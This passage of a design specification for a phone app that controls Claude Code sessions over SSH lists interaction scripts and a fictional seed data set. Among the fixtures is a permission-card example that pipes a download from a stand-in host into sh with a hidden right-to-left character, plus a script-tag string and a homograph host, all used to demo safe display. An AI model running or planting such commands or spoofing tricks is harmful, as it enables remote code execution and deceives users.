| every 1,000 | countdown text −1 | "59 s", "58 s"… (announced only at 30 s and 10 s) |
| User (path A) | **Restore** at any time ≤ 59 s | row returns at its sorted place; snackbar closes |
| 60,000 (path B) | `claude rm` (activity log) | snackbar "Removed" 4 s; s06 gone from every list |
| User (path C) | opens s06 from Search during the window | removal cancelled, "Removal cancelled: you used this session" |
- Boundary demo (panel "Jump to 59 s" / "Jump to 61 s"): at 59 s Restore works; at 61 s it is gone (US-097.1).

**IS-15 · Delete permanently with its plan** (SC-19, SC-56)
- s10 (saved, no process) → **Delete session…** → plan with 3 existing items (transcript, file-history,
  tasks) → **Delete** → 1,000 "Moving 3 items to the trash…" → Snackbar "Deleted. Restore from ⋮ › Restore deleted
  session…" → trash gains `t-04`. Refusal variant: s01 → "Stop it first…" with **Stop**.

**IS-18 · Setup gates and a mirrored page** (SC-15, SC-28; IS-18 trust, IS-18u trust in an unknown layout, IS-18f first run, IS-18k API key, IS-18l sign-in, IS-18p the Config page) (H-07, US-192, US-205)
- Acts on the session on screen, or Tide UI prototype. IS-18 shows a recognised trust prompt (answered in chat); the others a needs-terminal card named for the step, Open Terminal and Details only, nothing sent.

**IS-21 to IS-25 · Agents and prompts** (SC-15; US-205, US-206, US-209)
- On the session on screen, or README badges. IS-21 a sub-agent asks for permission; IS-22 a new MCP server; IS-23 a sandbox network connection; IS-24 a dialog Familiar does not recognise; IS-25 a permission prompt on a computer whose cards were declined.

**IS-26 · A send fails** (SC-15, SC-81) (US-210)
- Acts on Fix flaky login test: a user bubble "Run the login tests again" shows Sending, after 400 ms "Not sent" with **Retry** and **Report**; the
  record gets `send.failed` while the session was working.

**IS-27 · A message is too long** (SC-15) (US-218)
- README badges: a sent message, then "Prompt is too long." with **Compact now**.

**IS-28 · The next new session fails to start** (SC-14, SC-15) (US-220)
- Opens New session in Atlas web; after **Start session**: "Starting the session...", then "Could not start the session." and **Retry**.

**IS-29 · A tool call waits for permission** (SC-15) (F-128, US-022)
- Add rate limiter: the call of the open card is a row of its own above it, "Waiting to run 1 call" and "Waiting for permission"; Allow once turns it into a finished
  call, Deny into a failed one with the reason.

**IS-30 · The CLI copies a session instead of continuing it** (SC-15) (US-051)
- Opens Old spike: GraphQL (a background job, no process). A message to it reads "Not sent", with the row "The CLI started an empty copy instead of continuing
  this chat, so Familiar removed the copy and sent nothing."; **Retry** starts nothing more.

**IS-19 · The computer ran /clear** and **IS-20 · The computer ran /cd** (SC-15, SC-09) (H-05, US-191)
- Acts on the session on screen, or Fix flaky login test. IS-19: a new CLI session id, one muted row "Moved to the new session", the draft, queue and route stay.
  IS-20: the session moves to another folder of its computer (a project is added when none has it): one row "Now in {folder}", the sidebar row changes group.
  While the computer is offline or reconnecting the change waits and applies once at the next connection (two of the same kind count once).

**IS-16 · Restore from trash** (SC-57)
- SC-09 View menu (⋮) → **Restore deleted session…** → t-01 → confirm lists 5 items → **Restore** → 1,200 → the session
  "Scratch: regex tester" appears in Atlas web's project detail as saved (purple, idle), focus ring flash on its row;
  trash entry removed. `t-03` shows disabled "Manifest unreadable".

---

## F. Fake data set (seed for `js/data/fake-data.js`)

All names, hosts, paths, people and keys are fictional. Host names use `home.arpa` (RFC 8375) and the Tailscale CGNAT
range `100.64.0.0/10` with invented addresses; no real host, e-mail, token or key appears. Fingerprints and key lines are
visibly fake (`FAKE` inside). Time: `clockBaseIso = 2026-12-21T07:00:00Z` (shown as 2026-12-21 14:00 +07:00);
relative times below (`-5m`, `-3d`) are offsets from it. Every id is stable; scripts and screens refer to them.

### F.1 Computers
```
computers: [
 { id:'c-studio', name:'Studio desktop', monogram:'S', accent:'teal', user:'dev', os:'Linux (Ubuntu 26.04)',
   addresses:[{host:'studio.home.arpa', port:22, route:'lan'}, {host:'100.88.12.7', port:22, route:'tailscale'}],
   hostKey:{fp:'SHA256:FAKEq2Vt9mB0x7cRk4ZpL1sW8nYd3hJe6uTa5oGiQ0', changedFp:'SHA256:FAKEz9Lm3Qx0Pp7Wd2Rk8Ts4Vb6Nc1Hy5Je0Ga3Uo7'},
   status:'connected', routeInUse:'lan', attempt:0, connectedSince:'-62m', lastUpdated:'-0m',
   claudeVersion:'2.4.1', claudePath:'~/.local/bin/claude', hook:'installed', hookVersion:3, passwordAuth:true,
   currentProjectId:'p-atlas-web' },
 { id:'c-build', name:'Build box', monogram:'B', accent:'pink', user:'ci', os:'Linux (Debian 13)',
   addresses:[{host:'100.71.40.3', port:2222, route:'tailscale'}],
   hostKey:{fp:'SHA256:FAKEb7Hn2Kc9Lq4Xs1Vw6Pz3Rt8Mj5Dy0Ae2Gu7Fo4'},
   status:'connected', routeInUse:'tailscale', attempt:0, connectedSince:'-20m', lastUpdated:'-0m',
   claudeVersion:'2.6.0', hook:'outdated', hookVersion:2, passwordAuth:false, currentProjectId:'p-ledger' },
 { id:'c-travel', name:'Travel laptop', monogram:'T', accent:'slate', user:'dev', os:'macOS 16',
   addresses:[{host:'travel.home.arpa', port:22, route:'lan'}],
   hostKey:{fp:'SHA256:FAKEw4Ty8Ui2Op6As0Df3Gh7Jk1Lz9Xc5Vb2Nm8Qe4'},
   status:'unreachable', attempt:3, lastUpdated:'-3h', claudeVersion:'2.4.0', hook:'missing', currentProjectId:'p-tide' }
]
```
- `c-build` is 2.6.0 > tested range 2.5.x → SC-68 drift banner on its sessions. Its hook is `outdated` → SC-38 "Update
  available". `c-travel` is offline → "Not connected" section, stale data, IS-04 can bring it back.
- Onboarding (IS-07) adds a 4th computer `c-new` "Home server", `home-server.home.arpa`, user `dev`.

### F.2 Projects (8)
| id | computer | path | alias | pinned | recent | git | note |
|---|---|---|---|---|---|---|---|
| p-atlas-web | c-studio | /home/dev/work/atlas-web | Atlas web | yes | -10m | yes | current project of Studio; the file tree of §F.8 |
| p-atlas-api | c-studio | /home/dev/work/atlas-api | Atlas API | yes | -40m | yes | |
| p-work | c-studio | /home/dev/work | — | no | -2d | no | parent of atlas-web → **overlap** (purple) |
| p-kite | c-studio | /home/dev/labs/kite-cli | Kite CLI | no | -1d | yes | unrelated → **outside**; needs folder trust once (IS-13 target) |
| p-garden | c-studio | /home/dev/notes/garden | — | no | -5d | yes | Markdown notes |
| p-ledger | c-build | /srv/ledger-etl | Ledger ETL | yes | -20m | yes | current project of Build box |
| p-harbor | c-build | /home/ci/infra/harbor-config | Harbor config | no | -6d | yes | |
| p-tide | c-travel | /Users/dev/sketches/tide-ui | Tide UI | no | -3h | yes | offline computer |

### F.3 Sessions (24) — every state, ring case and relation

The icon column is the `data-icon` the status icon must have (§D.2): place-status, `-fork` for a fork, `running` for the arc.

| sessionId (uuid, fake) | short | title | computer · cwd | state | kind | proc | endState | other fields | Icon (DEC-165) |
|---|---|---|---|---|---|---|---|---|---|
| 0b1e…a001 | s01 | Fix flaky login test | studio · atlas-web | working | background | yes | — | IS-01 streams; activity "Running npm test" | `running` |
| 0b1e…a002 | s02 | Add rate limiter | studio · atlas-api | waiting | background | yes | — | card k-perm-1 pending (`rm -rf ./build && npm run build`); waitingFor "permission" | `outside-input` |
| 0b1e…a003 | s03 | Migrate invoices table | build · ledger-etl | waiting | background | yes | — | card k-q-1 (AskUserQuestion) | `root-input` |
| 0b1e…a004 | s04 | Plan dark mode | studio · atlas-web | waiting | background | yes | — | card k-plan-1 (plan) | `root-input` |
| 0b1e…a005 | s05 | Update README badges | studio · atlas-web | done | background | yes | — | group g-release; transcript with diff and image | `root-done` |
| 0b1e…a006 | s06 | Bump dependencies | studio · atlas-web | done | background | no | — | group g-chores; IS-14 removes it | `root-done` |
| 0b1e…a007 | s07 | Refactor parser | studio · kite-cli | stopped | background | no | — | failed (`state:'failed'` raw) word "failed"; API error at end | `outside-killed` |
| 0b1e…a008 | s08 | Explore caching | studio · atlas-web | panel | saved | yes | — | inPanel:true (VS Code); IS-12 | `root-idle` |
| 0b1e…a009 | s09 | Weekly notes cleanup | studio · garden | done | saved | no | done | — | `outside-done` |
| 0b1e…a010 | s10 | Sketch onboarding copy | studio · atlas-web | saved | saved | no | — | no endState → dot | `root-idle` |
| 0b1e…a011 | s11 | Rename env vars | build · harbor-config | interrupted | saved | no | interrupted | group g-chores | `outside-idle` |
| 0b1e…a012 | s12 | Try new router | studio · atlas-web | rewound | saved | no | done | rewoundTo s13 | `root-archived` |
| 0b1e…a013 | s13 | Try new router (fork) | studio · atlas-web | done | saved | no | done | forkedFrom s12 | `root-fork-done` |
| 0b1e…a014 | s14 | Workspace-wide lint | studio · /home/dev/work | working | background | yes | — | cwd parent of current → overlap | `running` |
| 0b1e…a015 | s15 | CLI flags review | studio · kite-cli | done | background | yes | — | — | `outside-done` |
| 0b1e…a016 | s16 | Seed staging data | build · ledger-etl | stopped | background | no | — | raw `stopped` (no "failed" word) | `root-killed` |
| 0b1e…a017 | s17 | Old spike: GraphQL | studio · atlas-api | done | background | no | — | lastActivity -20d → auto-archived (14 d) | `outside-archived` |
| 0b1e…a018 | s18 | Logo experiments | studio · atlas-web | done | background | no | — | archived by hand -2d | `root-archived` |
| 0b1e…a019 | s19 | Nightly ETL watch | build · ledger-etl | working | background | yes | — | attachedElsewhere:true (terminal on the computer) → read-only | `running` |
| 0b1e…a020 | s20 | Tide UI prototype | travel · tide-ui | working | background | yes | — | last known -3h, computer offline → Not connected | `running` |
| 0b1e…a021 | s21 | Split auth module | studio · atlas-web/.claude/worktrees/split-auth | done | background | no | — | worktree:true → Remove disabled | `inside-done` |
| 0b1e…a022 | s22 | Docs sweep | studio · atlas-web/docs | done | background | yes | — | sub-folder of current → shown as "docs · Docs sweep" | `inside-done` |
| 0b1e…a023 | s23 | Long investigation | studio · atlas-api | saved | saved | no | — | 2,000-entry transcript (paging), compaction, subagent, unknown item | `outside-idle` |
| 0b1e…a024 | s24 | Waiting archived | studio · atlas-web | waiting | background | yes | — | archived:true but needs you → shown in Needs you (US-094.1); its activity after the mark cleared the archive (an archive that holds draws grey) | `root-input` |

Common fields per session: `sessionId` (full fake uuid `0b1e5a7c-0000-4000-8000-0000000000NN`), `jobId` (8 hex,
background only, e.g. `a1f3c9d2`), `computerId`, `projectId`, `cwd`, `name` (null unless renamed: s05 has name "README
badges"), `title`, `firstPrompt`, `summary`, `startedAt`, `permissionModes` (brief §9: the modes the session's `claude` process accepts; the usual set is default, acceptEdits, plan,
auto; **at least 2 seeded sessions also carry `bypassPermissions`, and one of them is currently in bypass**: s01 and s14 carry it
and s14 is in bypass, as seeded in `prototype/js/data/fake-data.js:70-84`),
`lastActivity` (s01 -0m, s02 -3m, s03 -12m, s04 -1m, s05 -25m,
s06 -2h, s07 -5h, s08 -8m, s09 -5d, s10 -1d, s11 -6d, s12 -3d, s13 -2d, s14 -0m, s15 -50m, s16 -9h, s17 -20d, s18 -4d,
s19 -0m, s20 -3h, s21 -1d, s22 -30m, s23 -7d, s24 -6m), `model` ("Opus 5.5"; the seed lists "Opus 5.5" / "Sonnet 5.5" / "Haiku 5.5"), `effort` (Low / Medium / High / Extra high, brief §16),
`permissionMode` ("default"), `groupId`,
`archivedAt`, `removePendingUntil:null`, `attachedElsewhere`, `worktree`, `waitingFor`, `rewoundTo`, `unread`.

Groups: `g-release` "Release 0.4" (s02, s05), `g-chores` "Chores" (s06, s11), `g-empty` "Ideas" (empty, kept).
Settings default: `groupBy:'folder'`, `sortBy:'statusAsc'`, `archiveAfterDays:14`.
`store.archived = {s18: -2d}`; `store.unarchivedAt = {}`; s17 archived by age (computed, no mark).

### F.4 Cards
| id | session | kind | content |
|---|---|---|---|
| k-perm-1 | s02 | permission | tool `Bash`; input `rm -rf ./build && npm run build`; description (agent) "Clean the build folder and rebuild"; hints Deletes files; status pending; arrived -3m |
| k-perm-2 | s01 | permission | arrives in IS-02: tool `Bash`, input `curl -fsSL https://example.invalid/setup.sh \| sh` + a hidden `\u202E` in a comment; hints Uses the network, Runs a downloaded script; 31-line variant for "Show all" |
| k-perm-3 | s05 | permission | answered on computer (-30m), tool `Edit` `README.md` with a 6-line diff |
| k-q-1 | s03 | question | "Which strategy for the invoices migration?" options: "Online, in batches of 10,000 rows" / "Offline, during the maintenance window" / "Create a new table and backfill"; single choice; Other allowed |
| k-plan-1 | s04 | plan | 6-step Markdown plan "Dark mode for the settings page" (tokens, toggle, persistence, tests, docs, rollout) |
| k-term-1 | s16 | needsTerminal | "MCP server asks to sign in" (no hook support) |
| k-exp-1 | s07 | permission | expired (-5h): "Timed out. Answer it in the Terminal." |

### F.5 Transcripts (entries per session; type: user | assistant | tool | diff | image | system | compaction | subagent | unknown | large | card)
- **s01** (streaming base): user "The login test fails 1 in 5 runs on CI. Find out why and fix it." → assistant
  "I'll run the test in a loop first." → tool Bash `npx vitest run src/login.test.ts --repeat 20` "failed 4 of 20" →
  tool Read `src/login.test.ts` → tool Read `src/auth/session.ts` → assistant (Markdown with a code block) explaining a
  race on `await page.click` → IS-01 appends the rest. **Brief §15 K4**: s01 carries real `tool_use` / `tool_result` pairs
  (Read, Edit, Bash, Grep) and **two Task subagents**: *Explore* ("Find the flaky test", done, 6 tools, 1m 12s) and
  *general-purpose* ("Write the fix", running, 3 tools so far); each subagent carries its own tool calls (SC-85, the
  timeline groups and agent rows of SC-15). Some agents carry a token figure (e.g. "319.0k tokens") for the S5 right-hand text.
- **s02**: user "Add a rate limiter to the public API, 100 requests per minute per key." → 6 tool steps (collapsed "6
  steps") → assistant "Before I rebuild I need to clean the build folder." → card k-perm-1.
- **s03**: user prompt about invoices → tool Read `migrations/0042_invoices.sql` → card k-q-1.
- **s04**: plan-mode prompt → card k-plan-1.
- **s05**: user prompt → tool Edit `README.md` (+4 −1) → diff block (6 lines, word highlight on `v0.3.9` → `v0.4.0`)
  → image entry `assets/badges-preview.png` (thumbnail) → assistant "Done. The badges now point to the 0.4.0 release."
  → system "Attached from this phone" example; one user message tagged "from computer".
- **s07**: user prompt → tool steps → assistant error item "API error: overloaded (529)" → state failed → (H-04) ONE user record with three image blocks and the text
  "The parser output must look like [Image #1] and not like [Image #2]. Ignore [Image #3]." plus a pasted-content wrapper and three trailing `@path` lines (dropped from
  the bubble): two tiles (Screenshot_2026-12-21-09-12.png, IMG_0042.jpg); #3 (old mockup.png) is missing on the computer: no tile, token kept; then a meta record
  `[Image: source: ...]` that is not drawn.
- **s08** (H-03 demo, fixed ids `e-ta-*`, last): bookkeeping records skipped; hidden runs of 2, 3 and 1; a prompt with a system reminder; a slash command
  `/model opus` with its output; a task notification; a reminder-only prompt; a Read whose result ends with a hidden reminder (System note); an assistant record whose first block is an image (Unsupported item), one with no block (skipped) and one that starts with a tool-use block (drawn).
- **s08**: a normal conversation (read-only demo), last message -8m.
- **s11**: user prompt → tool step → user record "[Request interrupted by user]" shown as the muted system row "You stopped this
  turn." (H-12, US-187: one row at the interrupt marker, no action; the same row follows a Stop in the app).
- **s12**: conversation + system row "Rewound: continued in "Try new router (fork)"" with link to s13.
- **s23**: 2,000 generated entries (deterministic generator, not stored literally), a compaction divider at entry 800,
  a subagent chip "Subagent · 7 steps", an unknown record `{type:'telemetry_note'}` → skipped, no row (H-03), a large item 1.2 MiB, Markdown with raw HTML `<script>alert(1)</script>` shown as text, a remote
  image URL shown as text, a link whose label differs from target (shows real target), an IDN host `exаmple.test`
  (Cyrillic а → shows punycode `xn--exmple-4nf.test`).
- **s15** (decision digest): earlier reply with question `O-2` answered by a prompt the app did not send, a reply with a digest block (`O-9`, `O-4`, decisions `#12`, `#13`), a hostile reply (`O-20`, hidden characters); **s22**: a reply ending with a numbered "Decided for you" list (§SC-15 Decision digest).
- Outbox example: s10 has one queued message "Also draft the empty state copy" with status `queued-offline` when
  `c-studio` is forced offline.

### F.6 Terminal fixtures
- s01 terminal: a fake TUI frame (box-drawing border, status line "esc to interrupt") as static text lines with ANSI
  colours mapped to `--fam-term-*` tokens; input echoes typed characters; `/help` prints 6 lines.
- Trust prompt (IS-13 / SC-13): "Do you trust the files in this folder? /home/dev/labs/kite-cli  1. Yes, proceed  2.
  No, exit" — typing 1 + Enter accepts.
- Password prompt: `sudo apt install ripgrep` → "[sudo] password for dev:" → password mode.

### F.7 Approvals history (local)
12 entries over the last 7 days across s02, s05, s07, s11: 7 Allowed, 3 Denied (one with reason "Do not touch
production"), 2 Answered (question, plan). Newest first.

### F.8 File tree of `p-atlas-web` (one file per family of `rendering.md` §2)
`detect` = what content sniffing reports (shown in the preview header). `content` is a short literal or a generator
name; binary content is a short byte array for hex.

| Path | Family (detect) | Size | Notes |
|---|---|---|---|
| README.md | Markdown | 3.1 KiB | headings, list, table, code block, a ```mermaid block |
| src/app.ts | Code (TypeScript) | 4.2 KiB | 120 lines; used by IS-08 conflict |
| src/login.test.ts | Code (TypeScript) | 1.8 KiB | linked from s01 |
| src/auth/session.ts | Code | 2.6 KiB | |
| index.html | HTML | 2.2 KiB | has an inline `<script>` (blocked), an external `<img src="https://…">` (not fetched); used by IS-09 |
| data/users.csv | CSV (comma, quoted, CRLF) | 1.4 KiB | 25 rows × 5 columns incl. a quoted field with a comma and one with "é"; used by IS-09 |
| data/metrics.tsv | CSV (tab) | 0.9 KiB | |
| package.json | JSON (valid) | 1.1 KiB | |
| config/broken.json | JSON (invalid) | 0.2 KiB | "Line 4: unexpected ","" |
| config/feed.xml | XML | 0.8 KiB | |
| config/app.yaml | YAML | 0.4 KiB | |
| config/tool.toml | TOML | 0.3 KiB | |
| assets/logo.png | Raster image (PNG) | 24 KiB | 512×512 |
| assets/photo.heic | HEIF | 1.9 MiB | supported only when the panel's HEIF toggle is on |
| assets/icon.svg | SVG | 1.2 KiB | |
| assets/favicon.ico | ICO | 4.3 KiB | Later: info + hex |
| assets/scan.tiff | TIFF | 2.1 MiB | Out: "This format cannot be shown" + Save to phone |
| docs/spec.pdf | PDF | 312 KiB | 3 pages (M3 viewer) |
| docs/architecture.md | Markdown | 1.0 KiB | Mermaid block |
| docs/budget.xlsx | Office (OOXML spreadsheet) | 18 KiB | metadata only |
| media/demo.mp4 | Video (MP4) | 8.4 MiB | 0:42 (M3 player, simulated) |
| media/chime.ogg | Audio (Ogg) | 64 KiB | 0:03 |
| dist/release.tar.gz | Archive (gzip tar) | 2.4 MiB | 14 entries (SC-70) |
| dist/bundle.zip | Archive (zip) | 1.1 MiB | 6 entries, one encrypted |
| notebooks/explore.ipynb | Notebook | 22 KiB | 5 cells (M3) |
| patches/fix-login.diff | Diff/patch | 1.3 KiB | |
| logs/build.log | Log with ANSI | 12 KiB | colours Later; escapes stripped in M1 |
| logs/huge.log | Text, large | 48 MiB | "first 1 MiB of 48 MiB" (US-065) |
| data/app.sqlite | SQLite | 96 KiB | Later: table list |
| fonts/Display.woff2 | Font | 38 KiB | Later: sample |
| bin/blob.bin | Unknown binary | 4 KiB | hex: starts `7F 45 4C 46` (ELF) |
| .env | Protected | 0.3 KiB | never shown (US-066) |
| shared → ../atlas-api/shared | Symlink (outside project) | — | SC-71 |
| private/ | Folder, no read permission | — | disabled row "No permission to read" |
| `.gitignore`, `.vscode/` (dotfiles, shown normally), `.env` (protected, `lock`, never opens) | — | — | dotfiles are always shown (brief §18 N1); no hidden-files toggle |
| `node_modules/`, `.cache/`, `dist/` | Ignored | — | git-ignored: shown **dimmed** (`--fam-git-ignored`), no badge; no ignore toggle |

Other projects get 3–6 files each (README.md, a source file, a CSV for ledger-etl `exports/invoices-2026-11.csv` with
12,000 rows → read-only above 10,000).
**Git (brief §18 N1 seed, b13 owns `files-12`)**: `p-atlas-web` is a git repo on branch `plan/v1`, ahead 1 / behind 0, dirty
(`*`), with a mix of U / M / A / D / ignored (`!`) entries. Changes for SC-62 and the Explorer (the same list): M
`src/login.test.ts` +12 −3, M `src/auth/session.ts` +4 −1, A `src/auth/retry.ts` +38, D `src/legacy/old-auth.ts` −51, U
`notes.txt`, binary M `assets/logo.png` 24 KiB → 26 KiB: **6 changes**, so the git line reads `⎇ plan/v1*  ↑1 ↓0  · 6 changes ›`.

### F.9 Errors, trash, update, settings
- SSH error catalogue (UX-86) for `Force state = error`: refused "SSH is not running on Studio desktop (connection
  refused)"; timeout "Studio desktop did not answer. Is it awake and is your VPN on?"; auth "This phone's key is not
  on Studio desktop"; DNS "The name studio.home.arpa is unknown on this network".
- Trash: `t-01` "Scratch: regex tester" (studio · atlas-web, deleted 2026-12-18 09:12 +07:00, 5 items, manifest ok);
  `t-02` "Old prototype" (build · harbor-config, deleted 2026-12-10, 3 items); `t-03` corrupt manifest (shown disabled).
- Update: current `0.4.0`; available `0.4.1` (6.8 MiB, notes: 3 bullets, not a security release); a second variant
  `0.4.2-security` used by the panel toggle "Security update" (cannot be skipped).
- App: `onboarded:true` (the panel's "Start as new user" sets false and clears computers for IS-07), `appLock:true`,
  `lockAfterMin:1`, `notificationsAllowed:true`, `installPermission:false`, `backgroundPolicy:'whileRunning'`,
  `enterSends:true`, `lockScreenDetails:false`, `language:'en'`.
- Workspace: per computer current project (`computers[].currentProjectId`); `workspace.folders` (CONTRACT) = the
  path of the current project of the session's own computer, so `relationOf` is evaluated per computer.

### F.10 R2 seed additions (brief §24 S6, §25, §30, §31)
- **Context** (`context {used, limit}` per session, limit 1M tokens, the seeded models' window): s01 62 % (620k), s14 88 %, s05 31 %, s02 96 %; every other
  session has a value. The pie's thresholds are words from 80 % and from 95 %, one colour (DEC-190); there is no 95 % phone-side rule.
- **Compaction**: one seeded divider "Conversation compacted · 168k → 21k tokens" with a 3-5 line summary; "Compact now" in SC-88
  produces another.
- **Activity** (`activity: {phase, verbSeed, tokens}`): s01 and s14 carry it; IS-01 streams the phase changes thinking → running a
  command → reading files → editing, and the token count rises. The verb comes from the cat verb list of SC-15, chosen by a
  hash of the turn id.
- **Agents (SC-85)**: s01 carries the two Task subagents of §F.5 plus enough more to show "N earlier agents" (more than 10
  finished) and one background shell task with output; a session that never ran an agent hides the chip.
- **Workflow runs (SC-98)**: s01 one **running** run `review-changes` (phases Review and Verify; 4 + 2 agents; one failed
  agent); s14 one **done** run `lint-sweep` (1 phase, 5 agents) and one **stopped** run.
- **Bookmarks (SC-86)**: four seeded bookmarks (newest first): the router comparison table of s13 (25 min ago), "Here is a first version." of s12 (3 h),
  "There are three options…" of s08 (2 days) and one whose response is gone (s09, 4 days: "Response no longer available"), so every row kind shows on
  first open. Seed ids live in `chat-15`.
- **Demo turns for tables and the sticky prompt (OF3, OF4)**: "Try new router (fork)" (s13, writable, done) continues after its first exchange with
  four turns (ids `e-tbl-*`, lib `chat-20`): a 5-column options table (alignment `:--`, `--:`, `:-:`, inline code, a link, a long Notes cell, an escaped
  pipe, an empty cell); a response with an 8-column benchmark table (scrolls sideways on a phone) and a **120-row generated-routes table** (cut at 50 rows);
  a long recommendation (headings, lists, code) that answers a three-line prompt, so the sticky strip swaps three times, clamps to two lines and expands.
- **Agent configuration (SC-89..SC-97)**: per computer, MCP servers (one failed, which reconnects on the second try), installed
  plugins, hooks by event including Familiar's own non-removable hook, instruction and memory files, permission rules by scope,
  sandbox paths and hosts, usage (tokens today; no plan bars), status facts (Familiar 0.1.0, `claude` 2.5.3).

---

## G. Module ownership (one module per SC; file `js/screens/SC-nn.js` + `css/screens/SC-nn.css`)

Builders own the files of their SC IDs only (CONTRACT §1). Shared helpers of a module go to `js/lib/<module>-NN.js`
claimed through `proto-shell`. Suggested shared helpers (claim before writing): `sessions-01` session row + bullet,
`sessions-02` sort/group/relation (ports `model.js` SORTS, `groupBackground`, `buildProjectTree`), `sessions-03`
session menu actions (used by SC-19, SC-59, SC-15 overflow), `chat-01` transcript item renderers, `chat-02` composer,
`chat-03` card frame + lifecycle, `files-01` viewer registry (family → viewer), `files-02` breadcrumb browser (shared
by SC-12 and SC-29), `system-01` banner primitive, `system-02` biometric flow helper.

| Module | SC IDs | Count |
|---|---|---|
| **proto-sessions** | SC-09, SC-10, SC-11, SC-12, SC-14, SC-19, SC-20, SC-37, SC-49, SC-50, SC-51, SC-52, SC-53, SC-54, SC-55, SC-56, SC-57, SC-58, SC-59, SC-76, SC-78, SC-106 | 22 |
| **proto-chat** | SC-13, SC-15, SC-16, SC-18, SC-21, SC-22, SC-23, SC-24, SC-25, SC-26, SC-27, SC-28, SC-60, SC-61, SC-64, SC-72, SC-85, SC-86, SC-87, SC-88, SC-98, SC-99, SC-102, SC-104, SC-105, SC-107, SC-108 | 27 |
| **agent configuration** (builder `b21`; chat-14 helpers) | SC-89, SC-90, SC-91, SC-92, SC-93, SC-94, SC-95, SC-96, SC-97 | 9 |
| **proto-files** | SC-17, SC-29, SC-30, SC-31, SC-32, SC-33, SC-34, SC-35, SC-36, SC-62, SC-63, SC-69, SC-70, SC-71, SC-79, SC-100 | 16 |
| **proto-system** | SC-01, SC-02, SC-03, SC-04, SC-05, SC-06, SC-07, SC-08, SC-38, SC-39, SC-40, SC-41, SC-42, SC-43, SC-44, SC-45, SC-46, SC-47, SC-48, SC-65, SC-66, SC-67, SC-68, SC-73, SC-74, SC-75, SC-77, SC-80, SC-81, SC-82, SC-83, SC-84, SC-101 | 33 |
| **Total** | | **107** |

R1: the build is split among builders `b01`..`b20` (`b01` sidebar library, `b03` SC-09, `b05` redirects, `b09` SC-15 and SC-85,
and so on); the owner map is in `builder-brief.md` (not re-listed here, [UNVERIFIED]). SC-49, SC-50 and SC-10 are thin
redirects; SC-99 is the R3 side question (lib chat-18, owner feedback 2026-12-22). The R2 screens have builders `b20` (Command menu, Bookmarks,
Export) and `b21` (agent configuration), per the file headers.

Notes for splitting into many builders (waves of 20):
- Heaviest screens (split them into sub-builders by `js/lib` helper, not by sharing a screen file): SC-15 Chat
  (transcript renderers, composer, banners), SC-31 File preview (one viewer per family in `files-01`), SC-09 Sessions
  (with the sidebar library), SC-39 Settings, SC-83 shade.
- Screen-to-script map (each builder implements the hooks its scripts need; scripts in §E): SC-15 IS-01, IS-02,
  IS-03, IS-04, IS-12; SC-24 IS-02; SC-26/SC-27 IS-03; SC-66 IS-04; SC-06 IS-05; SC-08 IS-06; SC-01..SC-07, SC-14
  IS-07; SC-35 IS-08; SC-33/SC-63 IS-09; SC-40/SC-48 IS-10; SC-43/SC-73 IS-11; SC-18 IS-12; SC-20 IS-13; SC-55 IS-14;
  SC-56 IS-15; SC-57 IS-16; SC-44/SC-83/SC-84 IS-02.
- Wave order suggestion: wave 1 = shared libs + SC-09, SC-15, SC-37, SC-10, SC-11, SC-29, SC-31, SC-39, SC-66, SC-75,
  SC-83, SC-73 (the spine); wave 2 = cards, sheets and management flows; wave 3 = M2/M3/Later surfaces.

---

## H. Story coverage (US → SC)

Every M1, M2 and M3 story of `docs/plan/05-stories.md` (78 + 36 + 15 = 129) maps to at least one screen. "Partly"
means the prototype shows the UI but cannot show the measured part of the story (device timing, battery, host-side
behaviour); those parts are listed in H.4.

### H.1 M1 (80)
| Story | SC | Story | SC | Story | SC |
|---|---|---|---|---|---|
| US-001 | SC-02 | US-003 | SC-04 | US-004 | SC-05 |
| US-005 | SC-04 | US-006 | SC-06 | US-007 | SC-66, SC-37, SC-46 |
| US-009 | SC-38, SC-74 | US-010 | SC-01 | US-011 | SC-07 |
| US-012 | SC-68, SC-07 | US-013 | SC-08 | US-014 | SC-08, SC-38 |
| US-015 | SC-38, SC-07, SC-08 | US-016 | SC-08 (copy; partly) | US-017 | SC-09 |
| US-018 | SC-09 | US-019 | SC-19, SC-75 | US-020 | SC-15 |
| US-021 | SC-15 | US-022 | SC-15 | US-023 | SC-15 |
| US-024 | SC-15, SC-85 (drill-down now in scope, brief §15) | US-134 | SC-09, SC-15 | US-027 | SC-15 |
| US-028 | SC-15 | US-029 | SC-15, SC-58 | US-030 | SC-14 |
| US-031 | SC-21 | US-034 | SC-24 | US-035 | SC-24, SC-73 |
| US-036 | SC-26 | US-037 | SC-27 | US-038 | SC-24, SC-26, SC-27, SC-108 |
| US-039 | SC-28 | US-040 | SC-61 | US-129 | SC-15 (mode chip) |
| US-135 | SC-15 (sticky bar), SC-24 | US-041 | SC-16 | US-042 | SC-16 (password mode) |
| US-043 | SC-13, SC-16 | US-044 | SC-10, SC-12 | US-045 | SC-12 |
| US-046 | SC-76, SC-10 | US-047 | SC-12 | US-049 | SC-18 |
| US-050 | SC-18 | US-051 | SC-15 | US-052 | SC-15 |
| US-053 | SC-15 | US-136 | SC-09, SC-15 (all screens; layout panel) | US-054 | SC-44, SC-83, SC-84, SC-24 |
| US-055 | SC-45, SC-39 | US-056 | SC-42 | US-057 | SC-47, SC-39 |
| US-058 | SC-77 | US-026 | SC-15, SC-31 | US-059 | SC-29, SC-17 |
| US-060 | SC-31 | US-061 | SC-31 | US-062 | SC-31 |
| US-063 | SC-69 | US-064 | SC-36 | US-065 | SC-31 |
| US-066 | SC-31, SC-29 | US-067 | SC-71 | US-068 | SC-31, SC-79 |
| US-071 | SC-43, SC-39 | US-072 | SC-39 | US-073 | SC-40, SC-39 |
| US-074 | SC-41 | US-075 | SC-40, SC-48 | US-076 | SC-40 |
| US-077 | SC-68, SC-40 | US-078 | SC-39 | US-079 | SC-65 |
| US-080 | SC-65 | US-081 | SC-65, SC-79 | US-082 | SC-39, SC-80 |
| US-140 | SC-15 | US-141 | SC-29, SC-62 | | |

### H.2 M2 (46)
| Story | SC | Story | SC | Story | SC |
|---|---|---|---|---|---|
| US-083 | SC-32 | US-084 | SC-34, SC-32 | US-085 | SC-35 |
| US-086 | SC-32 | US-087 | SC-31 | US-088 | SC-63 |
| US-089 | SC-31, SC-33 | US-090 | SC-33 | US-091 | SC-31 |
| US-092 | SC-62 | US-093 | SC-54 | US-094 | SC-50, SC-19 |
| US-095 | SC-09, SC-51 | US-096 | SC-53, SC-49 | US-097 | SC-55 |
| US-098 | SC-19, SC-58 | US-099 | SC-20, SC-12 | US-002 | SC-03, SC-79 |
